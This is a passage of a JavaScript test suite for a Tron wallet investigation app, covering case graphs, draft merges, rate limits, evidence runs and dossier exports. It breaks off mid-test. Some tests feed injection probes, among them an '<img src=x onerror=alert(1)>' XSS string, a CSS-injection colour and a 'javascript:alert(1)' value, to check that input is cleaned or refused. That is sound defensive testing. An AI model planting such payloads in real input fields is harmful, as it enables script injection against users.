  const report = { id: checkId, address: tron, chain: 'tron', generatedAt: stamp, level: 'low', flags: [], evidence,
    counterparties: [{ address: party, inUsdt: 1, outUsdt: 1, flags: [] }] };
  const db = mockDatabase();
  const app = loadApp(db, { checkReports: { [checkId]: report }, ...options });
  const base = { title: 'Desk', notes: '', addresses: [tron], positions: {} };
  const created = await send(app.collection.POST, { method: 'POST', body: { ...base, id, graph: { positions: {}, snapshotIds: [checkId] } } });
  assert.equal(created.status, 201);
  const change = (baseVersion, fields, owner) => send(app.detail.PUT, { method: 'PUT', owner, body: { ...base, baseVersion, ...fields } });
  return { app, db, base, change };
}

test('desk: groups and node colours save, reopen, merge and clear; members keep only nodes of the graph (CA-4)', async () => {
  const { app, change } = await deskCase();
  const pair = { id: deskUuid(1), name: '  Exchange pair ' + RLO, color: 'plum', members: [`a:${tron}`, `a:${party}`, 'a:TMissingNodeOfTheGraphxxxxxxxxxxx'] };
  const thirteen = Array.from({ length: 13 }, (_, i) => ({ id: deskUuid(i + 1), name: 'G' + i, color: 'blue', members: [`a:T${i}`] }));
  assert.equal((await change(1, { groups: thirteen })).status, 400);
  assert.equal((await change(1, { groups: [{ ...pair, name: 'x'.repeat(61) }] })).status, 400);
  assert.equal((await change(1, { groups: [{ ...pair, color: '#ff0000' }] })).status, 400);
  assert.equal((await change(1, { nodeColors: { [`a:${tron}`]: 'red; background:url(x)' } })).status, 400);
  assert.equal((await change(1, { groups: [pair] }, 'bob')).status, 404);
  const saved = await change(1, { groups: [pair], nodeColors: { [`a:${party}`]: 'amber', 'a:TMissingNodeOfTheGraphxxxxxxxxxxx': 'teal' },
    graphView: { center: { x: 0, y: 0 }, zoom: 1, direction: 'all', riskOnly: false, order: 'time' } });
  assert.equal(saved.status, 200);
  const second = (await saved.json()).document;
  assert.deepEqual(second.groups, [{ id: deskUuid(1), name: 'Exchange pair', color: 'plum', members: [`a:${tron}`, `a:${party}`] }]);
  assert.deepEqual(second.nodeColors, { [`a:${party}`]: 'amber' });
  assert.equal(second.graphView.order, 'time');
  const reopened = (await (await send(app.detail.GET, { version: 2 })).json()).document;
  assert.deepEqual([reopened.groups, reopened.nodeColors, reopened.graphView.order], [second.groups, second.nodeColors, 'time']);
  const first = (await (await send(app.detail.GET, { version: 1 })).json()).document;
  assert.equal('groups' in first || 'nodeColors' in first, false, 'the first version stays as it was');
  assert.deepEqual(second.snapshots, first.snapshots);

  const kept = (await (await change(2, { notes: 'kept' })).json()).document;
  assert.deepEqual([kept.groups, kept.nodeColors], [second.groups, second.nodeColors], 'fields left out keep their value');
  const collapsed = { ...second.groups[0], collapsed: true };
  const local = { ...kept, groups: [collapsed], nodeColors: { [`a:${party}`]: 'brown', [`a:${tron}`]: 'teal' } };
  const merged = app.draftMerge.mergeCaseDraft(kept, local, { ...kept, notes: 'remote' }, {});
  assert.deepEqual([merged.conflicts, merged.document.groups, merged.document.nodeColors[`a:${tron}`], merged.document.notes],
    [[], [collapsed], 'teal', 'remote']);
  const clash = app.draftMerge.mergeCaseDraft(kept, local, { ...kept, groups: [{ ...second.groups[0], color: 'olive' }],
    nodeColors: { [`a:${party}`]: 'blue' } }, {});
  assert.deepEqual(clash.conflicts.map(item => item.field).sort(), ['group', 'nodeColor']);
  assert.deepEqual(clash.document.groups, [{ ...second.groups[0], color: 'olive' }], 'the saved value wins unless chosen');
  const chosen = app.draftMerge.mergeCaseDraft(kept, local, { ...kept, groups: [{ ...second.groups[0], color: 'olive' }] },
    { [`group:${deskUuid(1)}`]: 'local' });
  assert.deepEqual(chosen.document.groups, [collapsed]);
  const twice = app.draftMerge.mergeCaseDraft(kept, { ...kept, groups: [...kept.groups, { id: deskUuid(2), name: 'B', color: 'teal', members: [`a:${party}`] }] },
    { ...kept, groups: [] }, {});
  assert.deepEqual(twice.document.groups.map(item => item.members), [[`a:${party}`]], 'a node stays in one group after a merge');
  const many = Array.from({ length: 12 }, (_, i) => ({ id: deskUuid(i + 10), name: 'M' + i, color: 'blue', members: [`a:T${i}`] }));
  assert.equal(app.draftMerge.mergeCaseDraft(kept, { ...kept, groups: [...kept.groups, ...many.slice(0, 6)] },
    { ...kept, groups: [...kept.groups, ...many.slice(6)] }, {}).exceedsLimit, true);

  const changes = app.versionChanges.compareCaseVersions(first, second, 'ru');
  assert.ok(changes.some(item => item.group === 'nodeMark' && item.after?.title === 'Exchange pair'));
  assert.ok(changes.some(item => item.group === 'nodeMark' && item.after?.detail.includes('Янтарный')));
  const cleared = (await (await change(3, { groups: [], nodeColors: {}, graphView: null })).json()).document;
  assert.deepEqual([cleared.groups, cleared.nodeColors, cleared.graphView], [undefined, undefined, undefined]);
  assert.deepEqual((await (await send(app.detail.GET, { version: 2 })).json()).document.groups, second.groups);
});

test('desk: browser drafts and graph files carry groups, colours and the order; hostile groups are cleaned or refused', async () => {
  const { app, change } = await deskCase();
  const pair = { id: deskUuid(1), name: '<img src=x onerror=alert(1)>' + RLO, color: 'teal', members: [`a:${tron}`, `a:${party}`] };
  const document = (await (await change(1, { groups: [pair], nodeColors: { [`a:${tron}`]: 'olive' },
    graphView: { center: { x: 0, y: 0 }, zoom: 1, direction: 'all', riskOnly: false, order: 'time' } })).json()).document;
  assert.equal(document.groups[0].name, '<img src=x onerror=alert(1)>');
  const { captureCaseDraft, restoreCaseDraft, caseEditRequest, submittedCaseEdit, openBrowserCaseDraft } = app.browserDraft;
  const fields = { addressText: tron, nextAddress: '', snapshotInput: '', naming: false };
  const local = { ...document, groups: [{ ...document.groups[0], collapsed: true }], nodeColors: { [`a:${party}`]: 'brown' } };
  const draft = captureCaseDraft(local, document, 2, fields);
  const request = caseEditRequest(submittedCaseEdit(draft, deskUuid(9)));
  assert.deepEqual([request.groups, request.nodeColors, request.graphView.order], [local.groups, local.nodeColors, 'time']);
  assert.deepEqual(restoreCaseDraft(document, draft).groups, local.groups);
  const slot = raw => ({ tab: { getItem: () => raw, setItem() {}, removeItem() {} } });
  assert.deepEqual(openBrowserCaseDraft('k', slot(JSON.stringify(draft))).data.editable.groups, local.groups);
  for (const groups of [[{ ...pair, color: 'magenta' }], [{ ...pair, name: 'y'.repeat(61) }],
    Array.from({ length: 13 }, (_, i) => ({ id: deskUuid(i + 1), name: 'G', color: 'blue', members: [`a:T${i}`] }))]) {
    assert.equal(openBrowserCaseDraft('k', slot(JSON.stringify({ ...draft, editable: { ...draft.editable, groups } }))).data, undefined);
  }

  const file = (patch = {}) => JSON.stringify({ schema: 1, editable: { title: 'Imported', notes: '', addresses: [{ chain: 'tron', address: tron }],
    positions: {}, groups: [pair], nodeColors: { [`a:${tron}`]: 'olive', [`a:${party}`]: 'amber' }, futureField: { anything: true }, ...patch } });
  const imported = (await app.graphImport.parseGraphImport(file())).document;
  assert.deepEqual(imported.groups, [{ ...pair, name: '<img src=x onerror=alert(1)>', members: [`a:${tron}`] }],
    'a file keeps members that are addresses of the file, like node labels');
  assert.deepEqual(imported.nodeColors, { [`a:${tron}`]: 'olive' });
  assert.equal('futureField' in imported, false);
  for (const groups of [[{ ...pair, color: 'magenta' }], [{ ...pair, name: 'y'.repeat(61) }],
    Array.from({ length: 13 }, (_, i) => ({ id: deskUuid(i + 1), name: 'G', color: 'blue', members: [`a:${tron}`] }))]) {
    await assert.rejects(app.graphImport.parseGraphImport(file({ groups })), /import_format/);
  }
  const copy = app.graphImport.copyCaseGraph(document, { caseId: id, version: 2 });
  assert.deepEqual([copy.groups, copy.nodeColors], [document.groups, document.nodeColors]);
});

test('desk: an old saved graph opens unchanged; the new fields are optional and unknown fields are ignored (rollback)', async () => {
  const { app, db, change } = await deskCase();
  const old = (await (await send(app.detail.GET, { version: 1 })).json()).document;
  const stored = db.versions.find(row => row.version === 1).document;
  assert.deepEqual(old, JSON.parse(JSON.stringify(stored)), 'reading adds nothing');
  const edited = (await (await change(1, { notes: 'old client', futureField: { color: 'chartreuse' } })).json()).document;
  assert.equal(edited.notes, 'old client');
  assert.equal('futureField' in edited || 'groups' in edited || 'nodeColors' in edited, false);
  const later = { ...old, groups: [{ id: deskUuid(1), name: 'Later', color: 'blue', members: [`a:${tron}`] }], futureBlock: [1, 2, 3] };
  const { caseGraphViewsEqual, caseGraphView } = app.graphView;
  const view = { center: { x: 0, y: 0 }, zoom: 1, direction: 'all', riskOnly: false };
  assert.equal(caseGraphView.safeParse({ ...view, order: 'time', futureFlag: true }).success, true);
  assert.equal('futureFlag' in caseGraphView.parse({ ...view, futureFlag: true }), false);
  assert.equal(caseGraphView.safeParse({ ...view, order: 'random' }).success, false);
  assert.equal(caseGraphViewsEqual(view, { ...view, order: 'time' }), false);
  const older = caseGraphView.parse({ ...view, labels: { names: 'short', scores: true, amounts: 'auto', balances: false, categories: false } });
  assert.deepEqual(older.labels, { names: 'short', scores: true, amounts: 'auto' }, 'a view saved with the removed canvas captions still opens');
  const draft = app.browserDraft.restoreCaseDraft(later, { editable: {}, snapshots: [] });
  assert.deepEqual(draft.futureBlock, [1, 2, 3], 'a draft keeps blocks it does not know');
});

test('desk: a document at the size limit saves; one byte more is refused with case_size (409)', async () => {
  const { app } = await deskCase();
  const { caseTooLarge, createGraphDocument } = app.caseServer;
  const document = (await (await send(app.detail.GET, { version: 1 })).json()).document;
  const groups = Array.from({ length: 12 }, (_, i) => ({ id: deskUuid(i + 1), name: 'Я'.repeat(60), color: 'amber', members: [i % 2 ? `a:${tron}` : `a:${party}`] }))
    .slice(0, 2);
  const graph = { positions: {}, snapshotIds: [], groups, nodeColors: { [`a:${tron}`]: 'blue', [`a:${party}`]: 'teal' } };
  const LIMIT = 3 * 1024 * 1024;
  const probe = await createGraphDocument('alice', { ...document, notes: '' }, graph);
  const size = Buffer.byteLength(JSON.stringify(probe.document));
  const atLimit = await createGraphDocument('alice', { ...document, notes: 'x'.repeat(LIMIT - size) }, graph);
  assert.equal(Buffer.byteLength(JSON.stringify(atLimit.document)), LIMIT);
  assert.equal(caseTooLarge(atLimit.document), false);
  assert.deepEqual(atLimit.document.groups.map(item => item.members), groups.map(item => item.members));
  const over = await createGraphDocument('alice', { ...document, notes: 'x'.repeat(LIMIT - size + 1) }, graph);
  assert.deepEqual(over, { error: 'case_size', status: 409 });
});

test('CA-5: with the source limit at zero, expanding stops at the first read; the saved case and a saved report still open', async () => {
  const reads = [];
  // The daily pool at 0 is the emergency stop: every check is refused with 429 until the next UTC day.
  const { app } = await deskCase({ budget: { reserveGuest: async () => 'pool', reserveOwner: async () => 'pool',
    limitReply: () => Response.json({ error: 'rate_limit' }, { status: 429, headers: { 'Retry-After': '60' } }) } });
  const route = app.checkRoute();
  const post = address => { reads.push(address); return route.POST(new Request('https://wallet.example/api/check', {
    method: 'POST', headers: { 'content-type': 'application/json', origin: 'https://wallet.example', 'sec-fetch-site': 'same-origin' },
    body: JSON.stringify({ address }) })); };
  const peers = [party, 'TJvy8hFC2BBRLutKd4mYasLJezUFV4vPW3'];
  const outcomes = [];
  for (const address of peers) {
    const result = await app.loadGraphHistory({ address, chain: 'tron' }, () => post(address), () => assert.fail('no retry'));
    outcomes.push(result.ok ? 'ok' : result.response.status);
    if (!result.ok && result.response.status === 429) break;
  }
  assert.deepEqual(outcomes, [429], 'the first refused read stops the expansion');
  assert.deepEqual(reads, [party]);
  const saved = await app.loadGraphHistory({ address: tron, chain: 'tron' }, () => post(tron), () => assert.fail('no retry'), undefined,
    async () => Response.json({ id: checkId, report: { address: tron, chain: 'tron', facts: {} } }));
  assert.deepEqual([saved.ok, saved.snapshot?.fromSaved], [true, true], 'a saved report of the address opens instead');
  const opened = await send(app.detail.GET, {});
  assert.equal(opened.status, 200);
  assert.equal((await opened.json()).document.addresses[0].address, tron);
});

// Wave D1a: a scheme run as evidence of a case (02-decisions.md «Доказательство run»; engine tests 19 and 22; C-22, C-33).
const A1_TEXT = fs.readFileSync(path.join(__dirname, '../src/programs/relay/flows/demo/a1-report-policy.json'), 'utf8');
const RUN = 'd1a00000-0000-4000-8000-000000000001', FLOW = 'd1a00000-0000-4000-8000-0000000000f1';
/** A run of A1 as flow_run_read gives it. Its working document holds query values that no export may show. */
function flowRun(db, { owner = 'alice', run = RUN, approval = 'self' } = {}) {
  const versionSha = sha256(A1_TEXT);
  const body = JSON.stringify({ v: 1, run, seg: 0, key: 'manual:d1a00000-0000-4000-8000-0000000000aa', prev: null,
    flow: { id: FLOW, n: 1, sha256: versionSha },
    input: { report: { id: checkId, chain: 'tron', address: tron }, subject: 'wallet:tron:' + tron, sha256: '0'.repeat(64) },
    at: { started: '2026-12-17T10:00:00.000Z', finished: '2026-12-17T10:00:00.040Z' }, state: 'succeeded', outcome: 'review', quality: 'partial',
    fault: null, path: ['a1', 'a2', 'a3', 'a6'],
    trace: [{ s: 'a2', port: 'ok', ms: 3, read: [{ as: 'summary', lookup: 'report.summary', ok: true }, { as: 'trusted', lookup: 'list.contains', ok: true }] },
      { s: 'a3', port: 'review', ms: 1, hit: ['2'] }],
    rows: ['a3:2'],
    doc: { summary: { verdict: 'MARK-QUERY-VALUE', flagCodes: ['MARK-QUERY-CODE'] }, trusted: { hit: false, listId: 'd1a00000-0000-4000-8000-0000000000c1' },
      memo: 'MARK-WORKING-DOC' },
    fields: null });
  const read = { run, sha256: sha256(body), intact: true, journal: { seq: 9, sha256: sha256(body) },
    flow: { id: FLOW, name: 'А1 · отчёт', n: 1, sha256: versionSha, state: 'live', approval, intact: true, body: A1_TEXT },
    segments: [{ seg: 0, sha256: sha256(body), prev: null, body, createdAt: '2026-12-17T10:00:00.050Z', intact: true }] };
  db.flowRuns.set(owner + '/' + run, read);
  return read;
}

test('a scheme run joins a case once, with the fields of the export list only; a changed or foreign run is refused (C-22, C-33)', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Policy case' } });
  const read = flowRun(db);
  const attach = (body, owner = 'alice') => send(app.attachReport.POST, { method: 'POST', owner, body });
  assert.equal((await attach({ kind: 'run', id: 'not-a-run' })).status, 400);
  assert.equal((await attach({ kind: 'run', id: RUN }, 'bob')).status, 404, 'another owner\'s case');
  assert.equal((await attach({ kind: 'run', id: 'd1a00000-0000-4000-8000-0000000000ff' })).status, 404, 'an unknown run');
  // A segment text that no longer gives its sum, or a version text changed under its sum: no version names the run.
  const original = structuredClone(read);
  for (const change of [run => { run.segments[0].body = run.segments[0].body.replace('review', 'reviEw'); },
    run => { run.flow.body = run.flow.body.replace('А1', 'A1'); }, run => { run.intact = false; }]) {
    const changed = structuredClone(original);
    change(changed);
    db.flowRuns.set('alice/' + RUN, changed);
    const refused = await attach({ kind: 'run', id: RUN });
    assert.equal(refused.status, 409);
    assert.deepEqual(await refused.json(), { error: 'evidence_mismatch' });
  }
  assert.equal(db.versions.length, 1, 'a refused run writes no version');
  db.flowRuns.set('alice/' + RUN, original);
  const attached = await attach({ kind: 'run', id: RUN });
  assert.equal(attached.status, 200);
  assert.deepEqual(await attached.json(), { id, version: 2 });
  assert.deepEqual(await (await attach({ kind: 'run', id: RUN })).json(), { id, version: 2 }, 'the same run twice is one evidence');
  const [item] = db.versions.at(-1).document.evidence;
  assert.deepEqual(Object.keys(item).sort(), ['addedAt', 'address', 'chain', 'finishedAt', 'id', 'kind', 'outcome', 'quality', 'rows', 'scheme',
    'sha256', 'startedAt', 'state']);
  assert.deepEqual({ ...item, addedAt: undefined }, { kind: 'run', id: RUN, sha256: read.sha256, addedAt: undefined, chain: 'tron', address: tron,
    scheme: { id: FLOW, name: 'А1 · отчёт', n: 1, sha256: read.flow.sha256, approval: 'self' }, state: 'succeeded', outcome: 'review',
    quality: 'partial', rows: ['a3:2'], startedAt: '2026-12-17T10:00:00.000Z', finishedAt: '2026-12-17T10:00:00.040Z' });
  assert.doesNotMatch(jsonbText(db.versions.at(-1).document), /MARK-/, 'no query value or working document in the case version');
  // A version cites at most 20 runs.
  const full = { ...db.versions.at(-1).document, evidence: Array.from({ length: 20 }, (_, index) => ({ ...item, id: `d1a00000-0000-4000-8000-1${String(index).padStart(11, '0')}` })) };
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 2, p_document: full });
  flowRun(db, { run: 'd1a00000-0000-4000-8000-000000000002' });
  const limited = await attach({ kind: 'run', id: 'd1a00000-0000-4000-8000-000000000002' });
  assert.equal(limited.status, 400);
  assert.deepEqual(await limited.json(), { error: 'case_limit' });
});

test('a case with a run: every export shows «одобрено автором» and the export list, never query values or personal labels (engine 19, 22)', async () => {
  const renderer = await import('@react-pdf/renderer');
  const documents = [];
  const db = mockDatabase();
  const app = loadApp(db, { renderer, onDossierDocument: value => documents.push(value) });
  const { unzipSync } = require('fflate');
  // Personal labels of the run's wallet hold traps: name, category, reason and source of the entry.
  db.personalLabels.push({ id: checkId, owner_id: 'alice', chain: 'tron', address: tron, active: true, category: 'TRAP-CATEGORY', label: 'TRAP-LABEL',
    reason: 'TRAP-NOTE', source: 'https://trap.example/TRAP-SOURCE', list_name: 'TRAP-LIST', updated_at: stamp });
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Policy case' } });
  const read = flowRun(db);
  assert.equal((await send(app.attachReport.POST, { method: 'POST', body: { kind: 'run', id: RUN } })).status, 200);
  const get = (format, lang) => app.dossier[format === 'zip' ? 'POST' : 'GET'](new Request(
    `https://wallet.example/api/cases/${id}/dossier?version=2&lang=${lang}&format=${format}`,
    { method: format === 'zip' ? 'POST' : 'GET', headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
  const approval = { ru: 'одобрено автором', en: 'approved by the author' };
  for (const lang of ['ru', 'en']) {
    const dossier = await (await get('json', lang)).json();
    assert.deepEqual(dossier.runs, [{ id: RUN, sha256: read.sha256, addedAt: dossier.runs[0].addedAt, chain: 'tron', address: tron, scheme: 'А1 · отчёт',
      version: 1, versionSha256: read.flow.sha256, approval: 'self', state: 'succeeded', outcome: 'review', quality: 'partial', rows: ['a3:2'],
      startedAt: '2026-12-17T10:00:00.000Z', finishedAt: '2026-12-17T10:00:00.040Z' }]);
    assert.deepEqual(dossier.evidence.map(item => [item.reference, item.type, item.id]), [['E1', 'run', RUN]]);
    const [row] = app.csvCells(await (await get('csv', lang)).text()).filter(cells => cells[2] === 'scheme_run');
    assert.ok(row[12].includes(approval[lang]) && row[12].includes('А1 · отчёт'), row[12]);
    assert.deepEqual(JSON.parse(row[13]).rows, ['a3:2']);
    assert.equal((await get('pdf', lang)).status, 200);
    assert.ok(pdfText(documents.at(-1)).includes(approval[lang]), 'the PDF names the approval');
    const { unzipSync: unzipExcel } = require(require.resolve('fflate', { paths: [require.resolve('write-excel-file/node')] }));
    const sheets = Object.values(unzipExcel(new Uint8Array(await (await get('xlsx', lang)).arrayBuffer()))).map(xml => Buffer.from(xml).toString()).join('');
    assert.ok(sheets.includes(approval[lang]) && sheets.includes(read.sha256), 'the XLSX sheet of runs');
  }
  // No format carries a query value, the working document or a personal label; the package carries the exact run texts as proof.
  for (const lang of ['ru', 'en']) {
    for (const format of ['json', 'csv', 'xlsx', 'pdf']) {
      const response = await get(format, lang);
      const bytes = new Uint8Array(await response.arrayBuffer());
      const texts = format === 'xlsx' ? Object.values(require(require.resolve('fflate', { paths: [require.resolve('write-excel-file/node')] }))
        .unzipSync(bytes)).map(file => Buffer.from(file).toString()) : [Buffer.from(bytes).toString(format === 'pdf' ? 'latin1' : 'utf8')];
      if (format === 'pdf') texts.push(pdfText(documents.at(-1)));
      for (const text of texts) assert.doesNotMatch(text, /TRAP|MARK-/, `${format} ${lang}`);
    }
    const files = unzipSync(new Uint8Array(await (await get('zip', lang)).arrayBuffer()));
    for (const [name, bytes] of Object.entries(files)) {
      const text = Buffer.from(bytes).toString();
      assert.doesNotMatch(text, /TRAP/, name);
      if (name !== 'runs.json') assert.doesNotMatch(text, /MARK-/, name);
    }
    const proof = JSON.parse(Buffer.from(files['runs.json']));
    assert.deepEqual(proof.runs, [{ id: RUN, segments: [{ seg: 0, sha256: read.sha256, prev: null, text: read.segments[0].body }] }]);
    assert.deepEqual(proof.versions, [{ flow: FLOW, n: 1, sha256: read.flow.sha256, text: A1_TEXT }]);
  }
  // A run whose segment no longer gives the sum the version names stops the package, not the other formats.
  db.flowRuns.get('alice/' + RUN).segments[0].body = read.segments[0].body.replace('review', 'reviEw');
  const refused = await get('zip', 'en');
  assert.equal(refused.status, 409);
  assert.deepEqual(await refused.json(), { error: 'evidence_mismatch' });
  assert.equal((await get('json', 'en')).status, 200);
});

test('a schema 4 package with a run verifies offline, and each change of the run, its version or its fields is refused', async () => {
  const vm = require('node:vm');
  const { webcrypto, createHash } = require('node:crypto');
  const { unzipSync, zipSync } = require('fflate');
  const sha = bytes => createHash('sha256').update(bytes).digest('hex');
  const html = fs.readFileSync(path.join(__dirname, '../assets/verify-case.html'), 'utf8');
  const context = vm.createContext({
    matchTronReceipt: require('../src/lib/tron/receipt-proof.cjs').matchTronReceipt, fflate: require('fflate'), Blob, Uint8Array,
    crypto: webcrypto, URLSearchParams, location: { search: '?lang=en' }, navigator: { language: 'en' },
    document: { documentElement: {}, getElementById: () => ({ textContent: '' }) },
  });
  const offline = vm.runInContext(html.match(/<script>([\s\S]*?)<\/script>/)[1] + '\n({verify,unpack})', context);
  const owner = '0f8fad5b-d9cb-469f-a165-70867728950e';
  const db = mockDatabase();
  const app = loadApp(db, { renderer: await import('@react-pdf/renderer') });
  assert.equal((await send(app.collection.POST, { method: 'POST', owner, body: { id, title: 'Policy case' } })).status, 201);
  const read = flowRun(db, { owner });
  assert.equal((await send(app.attachReport.POST, { method: 'POST', owner, body: { kind: 'run', id: RUN } })).status, 200);
  const response = await app.dossier.POST(new Request(`https://wallet.example/api/cases/${id}/dossier?version=2&format=zip&lang=en`,
    { method: 'POST', headers: { authorization: owner } }), { params: Promise.resolve({ id }) });
  assert.equal(response.status, 200);
  const bytes = Buffer.from(await response.arrayBuffer());
  const check = async (archive, hash) => {
    const lines = [];
    await offline.verify(offline.unpack(new Uint8Array(archive)), hash, line => lines.push(line));
    return lines;
  };
  const lines = await check(bytes, response.headers.get('x-manifest-sha256'));
  assert.ok(lines.includes('Scheme run А1 · отчёт · version 1 · approved by the author · review · the sums of its segments and of the scheme version match'),
    lines.join('\n'));
  const files = unzipSync(bytes);
  const text = name => Buffer.from(files[name]).toString();
  const repack = (changes, removed = []) => {
    const next = { ...files, ...Object.fromEntries(Object.entries(changes).map(([name, value]) => [name, Buffer.from(value)])) };
    for (const name of removed) delete next[name];
    const manifest = JSON.parse(text('manifest.json'));
    manifest.files = manifest.files.filter(entry => !removed.includes(entry.name))
      .map(entry => ({ ...entry, size: next[entry.name].length, sha256: sha(next[entry.name]) }));
    next['manifest.json'] = Buffer.from(JSON.stringify(manifest) + '\n');
    return zipSync(next);
  };
  const refused = (archive, pattern = /does not match its sums|Unexpected package contents/) => assert.rejects(check(archive), pattern);
  const proof = JSON.parse(text('runs.json'));
  const segment = proof.runs[0].segments[0];
  const changedText = segment.text.replace('"outcome":"review"', '"outcome":"no_action"');
  // The text changed under its sum; then with a new sum, which the version no longer names.
  await refused(repack({ 'runs.json': JSON.stringify({ ...proof, runs: [{ ...proof.runs[0], segments: [{ ...segment, text: changedText }] }] }) }));
  await refused(repack({ 'runs.json': JSON.stringify({ ...proof, runs: [{ ...proof.runs[0],
    segments: [{ ...segment, text: changedText, sha256: sha(changedText) }] }] }) }));
  // The scheme version changed with its own sum; the outcome in dossier.json changed; the proof file left out.
  const scheme = proof.versions[0].text.replace('Политика', 'Полиитика');
  await refused(repack({ 'runs.json': JSON.stringify({ ...proof, versions: [{ ...proof.versions[0], text: scheme, sha256: sha(scheme) }] }) }));
  const dossier = JSON.parse(text('dossier.json'));
  await refused(repack({ 'dossier.json': JSON.stringify({ ...dossier, runs: [{ ...dossier.runs[0], outcome: 'no_action' }] }) }));
  await refused(repack({ 'dossier.json': JSON.stringify({ ...dossier, runs: [{ ...dossier.runs[0], approval: null }] }) }));
  await refused(repack({}, ['runs.json']));
  assert.equal(read.sha256, segment.sha256);
});

/* The report inside the graph (wave G2, 05-app.md §д, ADR-046): the composition block `graphReport` is saved with the version. */
test('graph report: the composition saves with a version, keeps only nodes of the graph, and is refused past its limits', async () => {
  const { app, change } = await deskCase();
  const missing = 'a:TMissingNodeOfTheGraphxxxxxxxxxxx';
  const report = { title: '  Report ' + RLO, conclusion: 'Line one\nLine two', nodes: [`a:${party}`, missing], notes: true, transfers: false };
  const nodes = count => Array.from({ length: count }, (_, i) => `a:T${String(i).padStart(33, 'x')}`);
  for (const refused of [{ ...report, nodes: nodes(151) }, { ...report, nodes: [`a:${tron}`, `a:${tron}`] }, { ...report, nodes: [] },
    { ...report, title: 'x'.repeat(101) }, { ...report, conclusion: 'x'.repeat(2001) }, { ...report, nodes: ['javascript:alert(1)'] },
    { ...report, notes: 'yes' }]) {
    assert.equal((await change(1, { graphReport: refused })).status, 400);
  }
  assert.equal((await change(1, { graphReport: { ...report, nodes: nodes(150) } }, 'bob')).status, 404);
  const saved = await change(1, { graphReport: report });
  assert.equal(saved.status, 200);
  const second = (await saved.json()).document;
  assert.deepEqual(second.graphReport, { title: 'Report', conclusion: 'Line one\nLine two', nodes: [`a:${party}`], notes: true, transfers: false },
    'the title is cleaned; a node the graph does not hold is dropped');
  const first = (await (await send(app.detail.GET, { version: 1 })).json()).document;
  assert.equal('graphReport' in first, false, 'the first version stays as it was');
  const kept = (await (await change(2, { notes: 'kept' })).json()).document;
  assert.deepEqual(kept.graphReport, second.graphReport, 'a save without the block keeps it');
  const onlyMissing = (await (await change(3, { graphReport: { ...report, nodes: [missing] } })).json()).document;
  assert.equal(onlyMissing.graphReport.nodes, 'visible', 'a list left empty becomes every visible node');

  const changes = app.versionChanges.compareCaseVersions(first, second, 'ru');
  const row = changes.find(item => item.group === 'graphReport');
  assert.equal(row.after.title, 'Report');
  assert.match(row.after.detail, /Выбранные узлы\n/);

  const local = { ...kept, graphReport: { ...kept.graphReport, conclusion: 'Mine' } };
  assert.deepEqual(app.draftMerge.mergeCaseDraft(kept, local, { ...kept, notes: 'remote' }, {}).document.graphReport, local.graphReport);
  const remote = { ...kept, graphReport: { ...kept.graphReport, conclusion: 'Theirs' } };
  const clash = app.draftMerge.mergeCaseDraft(kept, local, remote, {});
  assert.deepEqual(clash.conflicts.map(item => item.field), ['graphReport']);
  assert.equal(clash.document.graphReport.conclusion, 'Theirs', 'the saved value wins unless chosen');
  assert.equal(app.draftMerge.mergeCaseDraft(kept, local, remote, { graphReport: 'local' }).document.graphReport.conclusion, 'Mine');

  const created = (await send(app.collection.POST, { method: 'POST', body: { title: 'Fresh', notes: '', addresses: [tron], id: deskUuid(30),
    graph: { positions: {}, snapshotIds: [checkId], graphReport: report } } }));
  assert.equal(created.status, 201);
  const fresh = (await (await send(app.detail.GET, { caseId: deskUuid(30) })).json()).document;
  assert.equal('graphReport' in fresh, false, 'a new case starts with the default composition');
  assert.equal('graphReport' in app.graphImport.copyCaseGraph(kept, { caseId: id, version: 3 }), false, 'a copied case does not take the conclusion');
});

test('graph report: a browser draft carries the composition; the draft history marks it unsaved and does not undo it', async () => {
  const { app, change } = await deskCase();
  const document = (await (await change(1, { notes: 'base' })).json()).document;
  const report = { title: 'Draft report', conclusion: '', nodes: [`a:${tron}`], notes: false, transfers: true };
  const { captureCaseDraft, restoreCaseDraft, caseEditRequest, submittedCaseEdit, openBrowserCaseDraft } = app.browserDraft;
  const fields = { addressText: tron, nextAddress: '', snapshotInput: '', naming: false };
  const draft = captureCaseDraft({ ...document, graphReport: report }, document, 2, fields);
  assert.deepEqual(caseEditRequest(submittedCaseEdit(draft, deskUuid(9))).graphReport, report);
  assert.deepEqual(restoreCaseDraft(document, draft).graphReport, report);
  const slot = raw => ({ tab: { getItem: () => raw, setItem() {}, removeItem() {} } });
  assert.deepEqual(openBrowserCaseDraft('k', slot(JSON.stringify(draft))).data.editable.graphReport, report);
  const tooMany = Array.from({ length: 151 }, (_, i) => `a:T${i}`);
  assert.equal(openBrowserCaseDraft('k', slot(JSON.stringify({ ...draft, editable: { ...draft.editable,
    graphReport: { ...report, nodes: tooMany } } }))).data, undefined, 'a stored draft past the limit is not restored');

  const { caseGraphHistory, hasCaseDraftEdits } = app.graphHistory;
  const opened = caseGraphHistory({ past: [], future: [] }, { type: 'reset', document });
  assert.equal(hasCaseDraftEdits(opened.draft, document), false);
  const edited = caseGraphHistory(opened, { type: 'report', report });
  assert.equal(hasCaseDraftEdits(edited.draft, document), true);
  assert.equal(caseGraphHistory(edited, { type: 'report', report: { ...report } }), edited, 'the same composition changes nothing');
  assert.deepEqual([edited.past.length, caseGraphHistory(edited, { type: 'undo' }).draft.document.graphReport], [0, report]);
});

test('graph report: the dossier route gives the PDF of one saved version at the owner level and logs its sum after the build; a failed build or a changed version gives nothing out (TA-3, TA-5, TA-7, review F5)', async () => {
  const renderer = await import('@react-pdf/renderer');
  const documents = [];
  let failing = false;
  const { app, db, change } = await deskCase({ renderer, onDossierDocument: value => {
    if (failing) throw Error('fixture: the PDF build fails');
    documents.push(value);
  } });
  const sha = bytes => hashOf('sha256').update(bytes).digest('hex');
  const get = (version, { lang = 'ru', owner = 'alice', method = 'GET', format = 'graph-pdf' } = {}) => app.dossier[method](new Request(
    `https://wallet.example/api/cases/${id}/dossier?version=${version}&lang=${lang}&format=${format}`,
    { method, headers: owner ? { authorization: owner } : {} }), { params: Promise.resolve({ id }) });
  const text = () => pdfText(documents.at(-1)).replace(/\s+/g, ' ');
  // The owner's personal list entries for both addresses: nothing of them may reach the PDF (TA-3, C-33).
  for (const address of [tron, party]) {
